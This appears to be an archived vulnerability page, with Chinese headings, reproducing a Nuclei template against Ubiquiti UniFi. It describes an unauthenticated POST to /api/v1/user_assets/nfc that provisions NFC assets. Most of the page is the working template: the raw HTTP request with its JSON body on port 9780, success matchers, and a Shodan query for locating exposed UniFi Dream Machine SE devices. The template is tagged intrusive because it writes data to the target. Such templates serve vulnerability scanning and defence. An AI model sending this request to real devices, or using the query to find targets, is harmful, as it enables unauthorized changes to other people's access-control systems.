---
title: 'unifi-create-user: UniFi - Unauthenticated Creation Access For Users'
cve: ''
severity: 高危
type: ''
vendor: ubiquiti
product: UniFi
published: '2025-11-07'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/unifi/unifi-create-user.yaml
biupoc_url: https://poc.biu.life/ti/qVXXY-cl5YVYFlf5h17KWctzEBnNS20g_n4Um7TGZ7kXvaCkUT4q2sfFGWi2PEhFCJZD7JvvpZR5LYD3jXSmdv8U9rE4WHueUAmpX2J4NCMSQr1hYGk
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/unifi/unifi-create-user.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.2
---

# unifi-create-user: UniFi - Unauthenticated Creation Access For Users

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qVXXY-cl5YVYFlf5h17KWctzEBnNS20g_n4Um7TGZ7kXvaCkUT4q2sfFGWi2PEhFCJZD7JvvpZR5LYD3jXSmdv8U9rE4WHueUAmpX2J4NCMSQr1hYGk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UniFi
- **收录日期**：2025-11-07
- **PoC 状态**：Public

## 描述

The /api/v1/user_assets/nfc endpoint accepts unauthenticated POST requests with NFC provisioning data (e.g., alias, asset_id, nfc_id, tokens) and returns {"code":"CODE_SUCCESS"} over HTTP, confirming backend processing without any authentication or session validation.

## PoC

```yaml
id: unifi-create-user

info:
  name: UniFi - Unauthenticated Creation Access For Users
  author: DhiyaneshDk
  severity: high
  description: |
    The /api/v1/user_assets/nfc endpoint accepts unauthenticated POST requests with NFC provisioning data (e.g., alias, asset_id, nfc_id, tokens) and returns {"code":"CODE_SUCCESS"} over HTTP, confirming backend processing without any authentication or session validation.
  reference:
    - https://www.catchify.sa/post/cve-2025-52665-rce-in-unifi-os-25-000
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"UniFi Dream Machine SE"
  tags: unifi,unauth,vuln,intrusive

variables:
  rand_string: '{{to_lower(rand_text_alpha(6))}}'

http:
  - raw:
      - |
        @Host: {{Host}}:9780
        POST /api/v1/user_assets/nfc HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
          "alias": "{{rand_string}}",
          "asset_id": "1",
          "need_provision": true,
          "nfc_id": "1",
          "plain_token": "1",
          "sys_id": "1",
          "token": "1",
          "ua_card_id": "1",
          "ua_card_pub_key": "1"
        }

    matchers:
      - type: dsl
        dsl:
          - 'contains(body,"CODE_SUCCESS")'
          - 'contains(content_type, "application/json")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100bfe6738d849f654b6b7a73cc4138ce60ce0f43721916c17ea78e368ce179fc35022100a90cf38d66664875ae889bd18c6ecb202f667bb15815b19db3a79ee3641efa10:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unifi-create-user-unifi-unauthenticated-creation-access-for-users.yaml`](../../pocs/2025/2025_unifi-create-user-unifi-unauthenticated-creation-access-for-users.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/unifi/unifi-create-user.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.2
